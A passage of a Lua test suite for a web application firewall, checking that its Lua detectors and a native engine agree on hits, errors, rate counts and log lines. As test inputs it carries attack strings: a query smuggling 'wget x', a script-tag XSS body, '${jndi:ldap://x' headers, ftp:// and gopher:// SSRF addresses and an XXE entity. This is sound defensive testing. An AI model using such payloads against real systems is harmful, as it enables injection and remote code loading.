                       { len, 4096, 63, BY_ARGS, "lua_only1", "" }, { 4096, 4096, 41, BOTH, "", "" } }) do
    cfg.uri_scan_len, cfg.max_scan_len = c[1], c[2]
    fresh()
    ask({ uri = "/b", args = "f=../../a&b=1;wget x" }, {})
    check(calls == 1 and counts(101) == c[5] and counts(312) == c[6], "at " .. c[1] .. " and " .. c[2] .. ": 101 " ..
      counts(101) .. ", 312 " .. counts(312))
    local n = #logged
    now = now + 600
    ask({ uri = "/b" }, {})
    local l = lines("kind=waf_request_summary", n)
    check(l[1] and l[1]:find(" rules=" .. c[3] .. " ", 1, true) and l[1]:find("[=,]" .. c[4] .. "[, ]"),
      "off= at another limit: " .. tostring(l[1]))
  end
  cfg.uri_scan_len, cfg.max_scan_len = len, max
  -- a query that is not there is one without a hit
  fresh()
  set_only({ 332 })
  local n = #logged
  ask({ uri = "/b" }, { hits = { { 332, "OPEN", "" } } })
  check(counts(332) == "native_only1" and #lines("rule=332 lua=- native=OPEN ", n) == 1, "332 without a query: " .. counts(332))
end

-- ── What stays in the Lua: who posts markup, a plugin's ftp:// address; and a header's name
do
  local function one(id, c, answer)
    fresh()
    set_only({ id })
    local n = #logged
    ask(c, answer)
    return counts(id), lines("kind=waf_parity rule=" .. id .. " ", n)[1]
  end
  local mark = { hits = { { 330, "SCRIPT_TAG", "" } } }
  local post = { uri = "/x", method = "POST", headers = FORM, body = "a=<script>alert(1)</script>" }
  for k, v in pairs({ cookie = "wordpress_logged_in_x=1", uri = "/administrator/index.php",
                      headers = { authorization = "Basic x" } }) do
    local c = copy(post)
    c[k] = v
    check(one(330, c, mark) == "" and req._sum.clean == 1, "330 by its " .. k .. ": " .. counts(330))
  end
  local ftp = { hits = { { 701, "SSRF_FTP", "" } } }
  check(one(701, { uri = "/wp-admin/a.php", args = "u=ftp://x" }, ftp) == "" and one(701, { uri = "/a", args = "u=ftp://x" }, ftp)
    == "agree1", "701, an ftp:// address: " .. counts(701))
  check(one(701, { uri = "/wp-admin/a.php", args = "u=gopher://x" }, { hits = { { 701, "SSRF_GOPHER", "" } } }) == "agree1",
    "701, another one there: " .. counts(701))
  -- what ordinary content carries (docs/waf.md FP case 15) is a hit of neither
  for _, c in ipairs({ { "(file:///a/b.js:1:2)", "SSRF_FILE" }, { "tel://2102345678", "SSRF_DWORD_IP" } }) do
    local r = { uri = "/a", args = "u=" .. c[1] }
    check(one(701, r, {}) == "" and req._sum.clean == 1, "701, " .. c[1] .. ": " .. counts(701))
    check(one(701, r, { hits = { { 701, c[2], "" } } }) == "native_only1", "701, " .. c[1] .. " of the engine's: " .. counts(701))
  end
  -- 307: where the entity is from is half of its answer (without it a block is none)
  local c, l = one(307, copy(HIT[307][1]), { hits = { { 307, "XXE_SYSTEM", "", 0 } } })
  check(c == "other_tag1" and l:find("lua=XXE_SYSTEM+EXTERNAL native=XXE_SYSTEM ", 1, true), "307 without its number: " .. tostring(l))
  -- 328: of two headers the Lua names either one; a header is not the query
  local two = { uri = "/", headers = { ["x-a"] = "${jndi:ldap://x", ["x-b"] = "${${lower:j}ndi:x" } }
  check(one(328, two, { hits = { { 328, "LOWER:HDR:x-c", "" } } }) == "agree1", "328 of two headers: " .. counts(328))
  check(one(328, two, { hits = { { 328, "ENV:HDR:x-a", "" } } }) == "other_tag1", "328, one that never challenges: " .. counts(328))
  local weak = { uri = "/", headers = { ["x-a"] = "${env:a}" } }
  check(one(328, weak, { hits = { { 328, "SYS:HDR:x-b", "" } } }) == "agree1", "328 of two that never do: " .. counts(328))
  check(one(328, weak, { hits = { { 328, "JNDI:HDR:x-a", "" } } }) == "other_tag1", "328, one that may: " .. counts(328))
  check(one(328, two, { hits = { { 328, "JNDI", "" } } }) == "other_tag1", "328 of the query: " .. counts(328))
end

-- ── The request as a whole: the twin's words, one twin for two rules ─────────
do
  local R = req.RULES
  for _, t in ipairs({
    { 530, "NO_REFERER", "", 1, "NO_REFERER+IN_APP" }, { 530, "NO_REFERER", "", 0, "NO_REFERER" },
    { 10042, "OVERSIZE_WP_LOGGED_IN", "", 0, "OVERSIZE:WP_LOGGED_IN" }, { 10042, "OVERSIZE", "", 0, "OVERSIZE" },
  }) do
    check(R[t[1]](t[2], t[3], {}, t[4], {}) == t[5], t[1] .. ": " .. t[2] .. " is " .. tostring(R[t[1]](t[2], t[3], {}, t[4], {})))
  end
  local function one(ids, c, answer)
    fresh()
    set_only(ids)
    ask(copy(c), answer)
    local out = {}
    for _, id in ipairs(ids) do out[#out + 1] = id .. ":" .. counts(id) end
    return table.concat(out, " ")
  end
  -- 10011's mark that the twin looks for only once 10042 has said no
  local over = copy(HIT[10042][1])
  local both = { hits = { { 10011, "DESYNC", "", 1 }, { 10042, "OVERSIZE", "" } } }
  check(one({ 10011, 10042 }, over, both) == "10011: 10042:agree1", "10042's, not 10011's: " .. one({ 10011, 10042 }, over, both))
  -- also where the engine does not say 10042: it was left out, or not reported
  check(one({ 10011, 10042 }, over, { hits = { both.hits[1] }, nr = { 10042 } }) == "10011: 10042:nr1", "10042 not reported: "
    .. one({ 10011, 10042 }, over, { hits = { both.hits[1] }, nr = { 10042 } }))
  both.hits[1][4] = 0
  check(one({ 10011, 10042 }, over, both) == "10011:native_only1 10042:agree1", "a mark it always looks for")
  both.hits[1][4] = 1
  check(one({ 10011 }, HIT[10011][1], both) == "10011:agree1", "10042 is off: " .. one({ 10011 }, HIT[10011][1], both))
  -- a block of 10011 ends the question before 10042's
  fresh()
  set_only({ 10042 })
  waf.set_rule(NAME[10011], "block")
  local mark = copy(over)
  mark.args = "rest_route=/batch/v1&requests[0][path]=///"
  local n = #logged
  local _, _, _, r = ask(copy(mark), { hits = { { 10011, "DESYNC", "" }, { 10042, "OVERSIZE", "" } } })
  check(r == "block" and counts(10011) == "agree1" and counts(10042) == "not_run1" and #lines("kind=waf_parity", n) == 0,
    "10042 after 10011's block: " .. tostring(r) .. " " .. counts(10011) .. " / " .. counts(10042))
  -- 329 and 333: whose it is, by the cookie; an exclude of 329 silences both
  local obj = { hits = { { 333, "BASE64", "" } } }
  check(one({ 329, 333 }, HIT[333][1], obj) == "329: 333:agree1", "with a login cookie: " .. one({ 329, 333 }, HIT[333][1], obj))
  fresh()
  set_only({ 329, 333 })
  ask(setmetatable({ skip_rule_ids = { [329] = true } }, { __index = HIT[333][1] }), obj)
  check(counts(333) == "not_run1" and counts(329) == "", "329 excluded: " .. counts(329) .. " / " .. counts(333))
  -- 10018 / 10020, the same
  check(one({ 10018, 10020 }, HIT[10020][1], { hits = { { 10020, "LOSTPASSWORD", "" } } }) == "10018: 10020:agree1", "10020's")
  check(one({ 10018, 10020 }, HIT[10018][1], { hits = { { 10018, "LOSTPASSWORD", "" } } }) == "10018:agree1 10020:", "10018's")
  -- one of a pair is off: its half is nobody's to compare
  for _, p in ipairs({ { 10018, 10020 }, { 10020, 10018 } }) do
    local on, off = p[1], p[2]
    fresh()
    set_only({ on })
    local n = #logged
    ask(copy(HIT[off][1]), { hits = { { off, HIT[off][2], "" } } })
    check(counts(off) == "not_run1" and counts(on) == "" and #lines("kind=waf_parity", n) == 0,
      off .. " is off, " .. on .. " on: " .. counts(off) .. " / " .. counts(on))
  end
  -- 10030 reads a body that does not say it is JSON to JSON's length: another one is not compared
  local was = cfg.body_scan_budget
  cfg.body_scan_budget = copy(was)
  cfg.body_scan_budget.json = 16384
  check(one({ 10030 }, HIT[10030][1], {}) == "10030:", "10030 at another length of JSON: " .. counts(10030))
  cfg.body_scan_budget = nil
  check(one({ 10030 }, HIT[10030][1], {}) == "10030:", "10030 without one: " .. counts(10030))
  cfg.body_scan_budget = was
end

-- ── An answer that is none, and errors ───────────────────────────────────────
do
  set_only(IDS)
  fresh()
  ask(E(), { ret = -3 })
  ask(E(), { ret = -1 })
  ask(E(), { ret = -2 })
  check(req._sum.more_headers == 1 and req._sum.no_answer == 2 and req._sum.asked == nil and counts(10013) == "",
    "no answer is not compared")

  -- the check raises: no comparison of a half-run check
  local real = det.detect_cve_joomla_api_public
  det.detect_cve_joomla_api_public = function() error("raised in a test") end
  local ok = pcall(ask, E(), { hits = { MOCK } })
  det.detect_cve_joomla_api_public = real
  check(not ok and req._sum.raised == 1 and counts(10013) == "", "a check that raised")

  -- the engine's side raises: a line each, and after three no more questions
  fresh()
  local n = #logged
  for _ = 1, 5 do ask(E(), { raise = "boom\n\"x\"" }) end
  local l = lines("kind=waf_request_error", n)
  check(calls == 3 and #l == 3 and l[1]:find("in=ask err=", 1, true) and l[3]:find(" off=1 err=", 1, true)
    and not l[1]:find("\n", 1, true), "three errors: " .. calls .. " calls, " .. #l .. " lines, " .. tostring(l[3]))
  l = lines("kind=waf_request_summary", n)
  check(#l == 1 and l[1]:find(" error=3 spared=0 decided=0$"), "what was counted is written before it stops: " .. tostring(l[1]))
  fresh()
  n = #logged
  local f = req.RULES[10013]
  req.RULES[10013] = function() error("boom") end
  local _, r = ask({ uri = "/a" }, { hits = { MOCK } })
  req.RULES[10013] = f
  l = lines("kind=waf_request_error in=ask", n)
  check(r == nil and #l == 1, "an error in what a hit is in the twin's words: " .. tostring(l[1]))
  -- in the comparison
  fresh()
  n = #logged
  ask({ uri = "/a" }, {}) -- which rules: read
  local was = cfg.native_source
  cfg.native_source = setmetatable({}, { __index = function(_, id) return id == 10013 and error("boom") or "shadow" end })
  _, r = ask(E(), {})
  cfg.native_source = was
  l = lines("kind=waf_request_error in=settle", n)
  check(r and #l == 1, "an error in the comparison: " .. tostring(l[1]))
end

-- ── Which rules a worker compares ────────────────────────────────────────────
do
  set_only(IDS)
  -- the engine left 10013 out: its silence is no answer
  fresh(function(_, _, id) return id ~= 10013 and 1 or 0 end)
  ask(E({ ["user-agent"] = BROWSER }), {})
  check(counts(10013) == "" and req._sum.clean == 1, "not loaded: not compared")
  -- none loaded: one call to tell why. No rule to ask (`cfm edge waf off`, or all left
  -- out) is edge_health's to say; an engine that has some and cannot name them is ours.
  for ret, want in pairs({ [-1] = 0, [0] = 1 }) do
    fresh(function() return 0 end)
    local n = #logged
    for _ = 1, 3 do ask(E(), { ret = ret }) end
    check(calls == 1 and #logged - n == want and #lines("kind=waf_request_off not_loaded=" .. table.concat(IDS, ",") .. " ", n) == want,
      "no rule loaded, answer " .. ret .. ": " .. calls .. " calls, " .. (#logged - n) .. " lines")
  end
  -- none in shadow: no call
  local was = cfg.native_source
  for _, src in ipairs({ "lua", {}, { [416] = "shadow", [10013] = "lua" } }) do
    cfg.native_source = src
    fresh()
    ask(E(), {})
    check(calls == 0, "no rule in shadow: " .. calls .. " calls")
  end
  cfg.native_source = { [10013] = "shadow", [10006] = "lua" }
  fresh()
  ask(E({ ["user-agent"] = "w3 total cache" }), {})
  check(counts(10013) == "lua_only1" and counts(10006) == "", "10006 at lua: not compared")
  cfg.native_source = was
end

-- ── No answer, for a reason of ours: counted ─────────────────────────────────
do
  local d, was = new_dict(), ngx.shared
  ngx.shared = { cfm_metrics = d }
  local function n(what) return d.get(d, "wafsilent|" .. what .. "|" .. math.floor(now / 3600)) or 0 end
  set_only({ 10013 })
  fresh()
  waf._native_set_loaded(function() return 1 end, function() return 18 end) -- it has 614
  now = 3600 * 7000
  local from = #logged
  ask({ uri = "/a" }, {})
  ask({ uri = "/a" }, { ret = -3 })
  check(n("request") == 0, "an answer; and more header lines than an older engine reads, which the sender chose")
  ask({ uri = "/a" }, { ret = -1 })
  check(n("request") == 1, "a call that knows no answer")
  ask({ uri = "/a" }, { nr = { 10013 } })
  ask({ uri = "/a" }, { hits = { { 614, "BUDGET", "10013", 1 } }, nr = { 10013 } })
  ask({ uri = "/a" }, { hits = { { 614, "BUDGET", "10013", 2 } }, nr = { 10013, 301 } })
  check(n("rules") == 1, "a rule it gave up; 614 speaks of the others")
  for _ = 1, 3 do ask({ uri = "/a" }, { raise = "boom\nx" }) end
  check(n("request") == 4 and n("gave_up") == 0, "errors")
  ask({ uri = "/a" }, {})
  check(n("request") == 4 and n("gave_up") == 1, "and then this worker asks no more")
  local l = lines("kind=waf_no_answer", from)
  check(#l == 3 and l[1]:find("what=request why=rc=-1 host=", 1, true), "a line each: " .. table.concat(l, " / "))
  now = now + 3600 -- the lines' minute is over; this dictionary forgets nothing
  d.set(d, "wafsilent_log|request", nil)
  fresh()
  ask({ uri = "/b", host = "b.gr" }, { raise = "boom\nx" })
  l = lines("what=request", from)
  check(#l == 2 and l[2]:find("boom\\x0Ax host=b.gr uri=/b", 1, true), "the error in one line: " .. tostring(l[2]))
  -- a worker whose start failed never asks: that is no silence of the engine's rules' either
  now = now + 7200
  local broke = true
  fresh(function(...) if broke then broke = false; error("no rules") end return all_loaded(...) end)
  ask({ uri = "/a" }, {})
  ask({ uri = "/a" }, {})
  check(calls == 0 and n("gave_up") == 2, "a start that failed: " .. calls .. ", " .. n("gave_up"))
  fresh()
  ask({ uri = "/a" }, {})
  check(calls == 1 and n("gave_up") == 0, "a new worker asks")
  -- no engine at all is the check's to say
  req._set(nil)
  ask({ uri = "/a" }, {})
  check(n("request") == 0 and n("gave_up") == 0, "no engine")
  waf._native_set_loaded(nil)
  ngx.shared = was
end

-- ── The window's line ────────────────────────────────────────────────────────
do
  set_only(IDS)
  fresh(function(_, _, id) return id ~= 609 and 1 or 0 end)
  now = 300 * 1000
  local n = #logged
  ask({ uri = "/a", headers = { ["user-agent"] = BROWSER } }, {})
  ask(E({ ["user-agent"] = BROWSER }), { hits = { MOCK } })
  ask(E({ ["user-agent"] = BROWSER }), {})
  ask({ uri = "/a", headers = { ["user-agent"] = BROWSER } }, { ret = -3 })
  now = now + 299
  ask({ uri = "/", args = "pagename=..", headers = { ["user-agent"] = BROWSER } }, { hits = { { 10017, "ARG", "" } } })
  check(#lines("waf_request_summary", n) == 0, "nothing before the window ends")
  now = now + 1
  ask({ uri = "/a", headers = { ["user-agent"] = BROWSER } }, {})
  local l = lines("waf_request_summary", n)
  check(#l == 1 and l[1] == "[cfm_waf] kind=waf_request_summary v=1 window=300 start=300000 rules=108 not_loaded=609"
    .. " off=- asked=4 clean=1 more_headers=1 no_answer=0 raised=0 error=0 spared=0 decided=0 r10013=1/0/1/0/0/0/0 r10017=1/0/0/0/0/0/0",
    "the line: " .. tostring(l[1]))
  now = now + 900
  ask({ uri = "/a", headers = { ["user-agent"] = BROWSER } }, {})
  l = lines("waf_request_summary", n)
  check(#l == 2 and l[2]:find("start=300300 .* asked=1 clean=1 .* error=0 spared=0 decided=0$"), "the next one starts anew: " .. tostring(l[2]))
  waf.set_rule(NAME[10013], "disabled")
  now = now + 900
  ask({ uri = "/a", headers = { ["user-agent"] = BROWSER } }, {})
  l = lines("waf_request_summary", n)
  check(l[3] and l[3]:find(" not_loaded=609 off=10013 asked=1 ", 1, true), "a twin switched off is named: " .. tostring(l[3]))
  waf.set_rule(NAME[604], "disabled")
  now = now + 900
  ask({ uri = "/a", headers = { ["user-agent"] = BROWSER } }, {})
  l = lines("waf_request_summary", n)
  check(l[4] and l[4]:find(" off=604,613,10013 asked=1 ", 1, true), "604 off takes 613 with it: " .. tostring(l[4]))
  waf.set_rule(NAME[329], "disabled")
  now = now + 900
  ask({ uri = "/a", headers = { ["user-agent"] = BROWSER } }, {})
  l = lines("waf_request_summary", n)
  check(l[5] and l[5]:find(" off=329,333,604,613,10013 asked=1 ", 1, true), "329 off takes 333 with it: " .. tostring(l[5]))
end

-- a parity line's why= is what the twin read, and at most 30 a minute are written
do
  fresh()
  set_only(IDS)
  local n = #logged
  ask({ uri = "/", headers = { ["user-agent"] = "sqlmap/1" } }, {})
  ask({ uri = "/b", raw_uri = "/a/../b" }, {})
  ask({ uri = "/", headers = { ["user-agent"] = "php2shell-1" } }, {})
  local l = lines("kind=waf_parity", n)
  check(#l == 3 and l[1]:find("sqlmap/1", 1, true) and l[2]:find("raw=/a/../b", 1, true) and l[3]:find("php2shell-1", 1, true),
    "why=: " .. table.concat(l, " | "))
  -- every rule's line: what its twin read, and never a cookie or a credential
  local WHY = {
    [103] = "raw=/a/../b", [201] = "sqlmap/1", [202] = "Mozilla", [411] = "cl=0 ua=",
    [604] = "ct=text/html; charset=utf-7", [608] = "cl=1 te=chunked",
    [530] = "ref= ua=", [10011] = "cl=0 te= ct=",
    [10026] = "raw=/a/<b/onx=>", [10030] = "cl= te= ct=", [10034] = "cl=200 te= ct=application/x-www-form",
    [10042] = "cl=40000 te= ct=application/json", [10043] = "cl= te= ct=",
    [10021] = "te= ct=multipart/form-data; boundary=x", [10022] = "cl= te= ct=multipart/form-data",
    [10028] = "te= ct=application/json", [10033] = "te= ct=multipart/form-data", [10038] = "te= ct=application/json",
    [10039] = "te= ct=multipart/form-data", [338] = "cl= te= ct=", [10045] = "accept= session=0 login=0 cl= te= ct=",
    [337] = "ip=172.70.1.1 peer=172.70.1.1", [418] = "enc=mp n=1 past=1", [419] = "enc=mp n=1 F:a", [420] = "enc=mp n=1 glued=1",
    [501] = "cl= te= ct=application/x-www-form", [502] = "Mozilla", [510] = "cl= te= ct=", [511] = "cl= te= ct=", [512] = "cl= te= ct=",
    [613] = "ct=a/b", [10023] = "ua=php2shell-1 ct=",
  }
  for _, id in ipairs(IDS) do
    fresh()
    set_only(id == 613 and { 604, 613 } or id == 333 and { 329, 333 } or { id })
    local c = copy(HIT[id][1])
    c.headers = copy(c.headers or {})
    local carrier = (id == 308 or id == 330) and "x-a" or "authorization"
    c.headers.cookie = "sid=S3cret"
    c.headers[carrier] = (c.headers[carrier] or "Basic") .. " S3cret"
    if c.raw_uri then c.raw_uri = c.raw_uri .. "?token=S3cret" end
    n = #logged
    ask(c, {})
    l = lines("kind=waf_parity rule=" .. id .. " ", n)
    local why = l[1] and l[1]:match(" why=(.*)$")
    why = why and why:gsub("\\x20", " ")
    check(#l == 1 and (WHY[id] and why and why:find(WHY[id], 1, true) or not WHY[id] and why == nil),
      id .. "'s why=: " .. tostring(l[1]))
    check(#lines("S3cret", n) == 0, id .. ": a secret in the log")
  end
  fresh()
  set_only(IDS)
  n = #logged
  for _ = 1, 50 do ask(E(), {}) end
  check(#lines("rule=10013", n) == 30 and counts(10013) == "lua_only50", "the cap: " .. #lines("rule=10013", n))
end

-- ── The rules that count: the engine's count beside the Lua's ───────────────
do
  local function n_of(id)
    local c, out = req._sum["n" .. id] or {}, {}
    for _, k in ipairs({ "same", "other", "over", "native_over", "none" }) do if c[k] then out[#out + 1] = k .. c[k] end end
    return table.concat(out, " ")
  end
  for id, t in pairs({ [501] = { "auth_window_sec", "AUTH_WP_LOGIN", 20, 8 }, [502] = { "auth_wp_login_head_window_sec", "AUTH_WP_LOGIN_HEAD", 20, 3 },
                       [512] = { "xmlrpc_post_window_sec", "AUTH_WP_XMLRPC_POST_BURST", 60, 6 } }) do
    fresh()
    set_only({ id })
    local s, last = "rule " .. id .. "'s count: ", nil
    local answer = { hits = { { id, t[2], "" } } }
    for i = 1, t[4] do
      local _, r = ask(copy(HIT[id][1]), answer)
      check((r ~= nil) == (i == t[4]), s .. "the Lua's verdict at " .. i)
    end
    check(n_of(id) == "same" .. t[4] .. " over1 native_over1" and counts(id) == "agree" .. t[4] and rated[id .. " " .. t[2] .. " 192.0.2.1 " .. t[3] * 1000] == t[4],
      s .. n_of(id) .. ", " .. counts(id))
    -- an IPv6 client is its /64
    ask(setmetatable({ ip = "2001:db8:1:2::9" }, { __index = copy(HIT[id][1]) }), answer)
    check(rated[id .. " " .. t[2] .. " 2001:db8:1:2::/64 " .. t[3] * 1000] == 1, s .. "an IPv6 client")
    -- another count, below the threshold and past it; none
    fresh()
    for _, c in ipairs({ { 2, "other1" }, { 99, "other2 native_over1" }, { -3, "other2 native_over1 none1" } }) do
      rate_says = c[1]
      ask(copy(HIT[id][1]), answer)
      check(n_of(id) == c[2], s .. c[1] .. ": " .. n_of(id))
    end
    rate_says = nil
    local from = #logged
    now = now + 600
    ask({ uri = "/a" }, {})
    last = lines("waf_request_summary", from)[1]
    check(last and last:find(" r" .. id .. "=3/0/0/0/0/0/0 n" .. id .. "=0/2/0/1/1$"), s .. tostring(last))
    -- the operator's own window
    local was = cfg[t[1]]
    cfg[t[1]] = 7
    fresh()
    ask(copy(HIT[id][1]), answer)
    check(rated[id .. " " .. t[2] .. " 192.0.2.1 7000"] == 1, s .. "the window as configured")
    cfg[t[1]] = was
    -- only what both sides say counts, and nothing where nothing may
    fresh()
    ask(copy(HIT[id][1]), {})
    ask({ uri = "/a" }, answer)
    ask(setmetatable({ critical_only = true }, { __index = copy(HIT[id][1]) }), answer)
    check(rated.n == nil and n_of(id) == "", s .. "counted: " .. tostring(rated.n))
    -- the comparison switched off, or not one: nothing is counted
    fresh()
    local src = cfg.native_source[id]
    cfg.native_source[id] = "lua"
    set_only({ id, 10013 })
    ask(copy(HIT[id][1]), answer)
    check(calls == 1 and rated.n == nil and n_of(id) == "", s .. "its comparison off: " .. tostring(rated.n))
    cfg.native_source[id] = src
    set_only({ id })
    -- an engine without the call
    req._set(engine, all_loaded, function() end)
    ask(copy(HIT[id][1]), answer)
    check(counts(id) == "agree1" and n_of(id) == "", s .. "an older engine")
  end
  -- 512 does not count what 511 stops, and the engine is not asked to
  fresh()
  set_only({ 511, 512 })
  waf.set_rule(NAME[511], "block")
  ask(copy(HIT[511][1]), { hits = { { 511, "AUTH_WP_XMLRPC_PINGBACK", "", 1 }, { 512, "AUTH_WP_XMLRPC_POST_BURST", "" } } })
  check(counts(511) == "agree1" and counts(512) == "not_run1" and rated.n == nil, "a pingback stopped: " .. counts(512))
  -- Jetpack by its words and its address is none of 510 to 512; by its words alone it is
  for _, id in ipairs({ 510, 511, 512 }) do
    for ip, want in pairs({ ["192.0.64.1"] = "", ["192.0.2.1"] = "agree1" }) do
      fresh()
      set_only({ id })
      ask(setmetatable({ ip = ip, args = "for=jetpack" }, { __index = copy(HIT[id][1]) }),
        { hits = { { id, HIT[id][2], "", id == 511 and 3 or 2 } } })
      check(det.is_jetpack_ip(ip) == (want == "") and counts(id) == want, id .. " of Jetpack from " .. ip .. ": " .. counts(id))
    end
  end
  -- a call whose method cannot be seen is 510's, whatever 510 is set to
  fresh()
  set_only({ 510 })
  ask({ uri = "/xmlrpc.php", method = "POST", headers = {}, body = ("x"):rep(32768) }, { hits = { { 510, "AUTH_WP_XMLRPC_HIDDEN_METHOD", "" } } })
  check(counts(510) == "agree1", "a hidden method: " .. counts(510))
  -- a wishlist's link that 530 counted is not 531's
  fresh()
  set_only({ 530, 531 })
  ask({ uri = "/", args = "add-to-cart=1&add_to_wishlist=9", headers = VIEW }, { hits = { { 530, "NO_REFERER", "" }, { 531, "NO_REFERER", "" } } })
  check(counts(530) == "agree1" and counts(531) == "not_run1", "530 and 531: " .. counts(530) .. ", " .. counts(531))
end

-- ── At "native": what a clean answer spares ─────────────────────────────────
do
  local was = cfg.native_source
  local function sources(src, but)
    cfg.native_source = {}
    for _, id in ipairs(IDS) do cfg.native_source[id] = src end
    for id, s in pairs(but or {}) do cfg.native_source[id] = s end
  end
  local group = {}
  for _, g in ipairs(req.TOGETHER) do for _, id in ipairs(g) do group[id] = g end end
  -- the modes a rule's twin needs to run, and to be the one that answers
  local function only(id) set_only({ id, id == 613 and 604 or id == 333 and 329 or nil }) end
  -- a request its twin hits: how many times until the Lua says so (those that count)
  local function lua_says(id, answer, more)
    local reason
    for _ = 1, (id == 501 or id == 502 or id == 512) and 8 or 1 do
      local c = copy(HIT[id][1])
      for k, v in pairs(more or {}) do c[k] = v end
      local hit, r = ask(c, answer)
      reason = hit and r or reason
    end
    return reason ~= nil
  end
  local function start_line(n) return (lines("kind=waf_request_native", n)[1] or ""):gsub("^%[cfm_waf%] kind=waf_request_native ", "") end

  for _, id in ipairs(IDS) do
    local s = "rule " .. id .. " at native, "
    only(id)
    -- the engine says clean of a request the twin would hit: the twin did not run. So its
    -- guard is there, and is its own (the next case).
    sources("native")
    fresh()
    local n = #logged
    check(not lua_says(id, {}) and req._sum.spared == req._sum.asked and req._sum.clean == req._sum.asked and counts(id) == "",
      s .. "a clean answer: " .. counts(id) .. " spared=" .. tostring(req._sum.spared))
    check(start_line(n) == "spared=" .. table.concat(IDS, ",") .. " kept=-", s .. "the line: " .. start_line(n))
    -- every rule but it (and those of the same twin) is spared: it answers
    sources("native", { [id] = "shadow" })
    fresh()
    n = #logged
    check(lua_says(id, {}) and counts(id):find("^lua_only%d+$") and req._sum.spared == req._sum.asked, s .. "but it: " .. counts(id))
    local kept = {}
    for _, g in ipairs(group[id] or {}) do if g ~= id then kept[#kept + 1] = g end end
    check(start_line(n):match(" kept=(.*)$") == (kept[1] and table.concat(kept, ",") or "-"), s .. "but it, kept: " .. start_line(n))
    -- it alone at native
    sources("shadow", { [id] = "native" })
    fresh()
    n = #logged
    lua_says(id, {})
    check((counts(id) ~= "") == (group[id] ~= nil), s .. "it alone: " .. counts(id))
    check(start_line(n) == (group[id] and "spared=- kept=" .. id or "spared=" .. id .. " kept=-"), s .. "it alone: " .. start_line(n))
    -- another rule's hit, or one this Lua does not know, or another that could not be
    -- reported: of this one the engine says nothing, and its twin is not asked
    sources("native")
    local other = id == 10013 and 10037 or 10013
    for what, a in pairs({ ["another's hit"] = { hits = { { other, "X", "" } } }, ["another not reported"] = { nr = { other } },
                           ["a rule this Lua does not know"] = { hits = { { 99999, "X", "" } } } }) do
      fresh()
      check(not lua_says(id, a) and counts(id) == "" and (req._sum.spared or 0) == 0 and req._sum.decided == req._sum.asked, s .. what .. ": " .. counts(id))
    end
    -- the engine has no answer: the twin
    for what, a in pairs({ ["not reported"] = { nr = { id } }, ["no rules"] = { ret = -1 }, ["a bad call"] = { ret = -2 },
                           ["more headers"] = { ret = -3 }, ["an error"] = { raise = "x" } }) do
      fresh()
      check(lua_says(id, a) and req._sum.spared == nil, s .. what)
    end
    -- of rules with one twin, one that hit and one that could not be reported: the twin for both
    for _, g in ipairs(group[id] or {}) do
      if g ~= id then
        fresh()
        check(lua_says(id, { hits = { { g, "X", "" } }, nr = { id } }), s .. "not reported beside " .. g .. "'s hit")
      end
    end
    fresh(function(_, _, x) return x ~= id and 1 or 0 end)
    n = #logged
    check(lua_says(id, {}), s .. "not loaded")
    kept[#kept + 1] = id
    table.sort(kept)
    check(start_line(n):match(" kept=(.*)$") == table.concat(kept, ","), s .. "not loaded: " .. start_line(n))
  end

  -- 10028's other detector: a cart's own routes
  sources("native")
  only(10028)
  local entity = { uri = "/rest/V1/guest-carts/a/items", method = "POST", headers = { ["content-type"] = "application/xml" },
                   body = '<?xml version="1.0"?><!DOCTYPE c [<!ENTITY f "x">]><cartItem>&f;</cartItem>' }
  fresh()
  check(not ask(copy(entity), {}) and req._sum.spared == 1, "10028 of a cart, spared")
  sources("native", { [10028] = "shadow" })
  fresh()
  check(ask(copy(entity), {}) and counts(10028) == "lua_only1", "10028 of a cart: " .. counts(10028))

  -- A hit is the engine's to say. Of each rule's request: check()'s answer with every detector
  -- of the Lua switched off is the one the twin gives, at every mode, down to the list of hits
  -- and the evidence line.
  do
    local function show(c, answer, native)
      sources(native and "native" or "shadow")
      fresh()
      local from = #logged
      local out
      for _ = 1, c.times or 1 do
        local got = { ask(copy(c), answer) }
        local hits = {}
        for _, h in ipairs(got[5] or {}) do
          hits[#hits + 1] = h.waf_rule_id .. " " .. h.reason .. " " .. h.action .. " " .. tostring(h.ttl)
        end
        out = tostring(got[2]) .. " | " .. tostring(got[3]) .. " | " .. tostring(got[4]) .. " | " .. tostring(got[6])
          .. " | " .. table.concat(hits, "; ")
      end
      local ev = lines("evidence rule=", from)
      return out .. " | " .. (ev[1] or "-")
    end
    local on = {}
    for k, f in pairs(det) do if type(f) == "function" and k:find("^detect_") then on[k] = f end end
    local function twins(yes)
      for k, f in pairs(on) do
        det[k] = yes and f or function() error("the twin ran: " .. k, 0) end
      end
    end
    -- what the engine gives these for the evidence line
    local VALUE = { [10034] = "http://a/b", [10036] = "system" }
    for _, id in ipairs(IDS) do
      local c, h = copy(HIT[id][1]), HIT[id]
      c.times = (id == 501 or id == 502 or id == 512) and 8 or 1
      for _, mode in ipairs({ "logonly", "challenge", "challenge_v2", "block" }) do
        only(id)
        for _, x in ipairs({ id, id == 333 and 329 or nil }) do waf.set_rule(NAME[x], mode) end
        waf._evidence_reset()
        local value = VALUE[id] or h[3]
        local want = show(c, {}, false)
        if VALUE[id] then value = want:match('value="[^"]-([^="]*)"$') or value end
        waf._evidence_reset()
        twins(false)
        local said = { { id, h[2], value, h[5] } }
        if id == 613 then said[2] = { 604, "CT_NON_STRING", "" } end -- its request is one of 604's too
        local got = show(c, { hits = said }, true)
        twins(true)
        -- the Lua names one of several headers, or the engine another
        if id ~= 308 and id ~= 321 then
          check(want:find("WAF_", 1, true) and got == want, "rule " .. id .. " decided at " .. mode .. ":\n  twin   " .. want .. "\n  engine " .. got)
        end
        check(counts(id):find("^decided%d+$"), "rule " .. id .. " decided: " .. counts(id))
      end
    end
    -- where the vhost excludes the rule, or its owner switched the WAF off, a hit is none here too
    sources("native")
    only(10013)
    fresh()
    check(not ask({ uri = "/a", skip_rule_ids = { [10013] = true } }, { hits = { MOCK } }), "excluded")
    check(ask({ uri = "/a", critical_only = true }, { hits = { MOCK } }), "critical_only: a kept family")
    only(335)
    fresh()
    check(not ask({ uri = "/a", critical_only = true }, { hits = { { 335, "LFI_ABS", "" } } }), "critical_only")
    only(10013)
    fresh()
    waf.set_rule(NAME[10013], "disabled")
    check(not ask({ uri = "/a" }, { hits = { MOCK } }), "switched off here")
  end

  -- an engine that cannot count: the rules that count keep their twins
  only(512)
  req._set(engine, all_loaded, function() return "the request" end, nil)
  dict, calls = new_dict(), 0
  local kept = 0
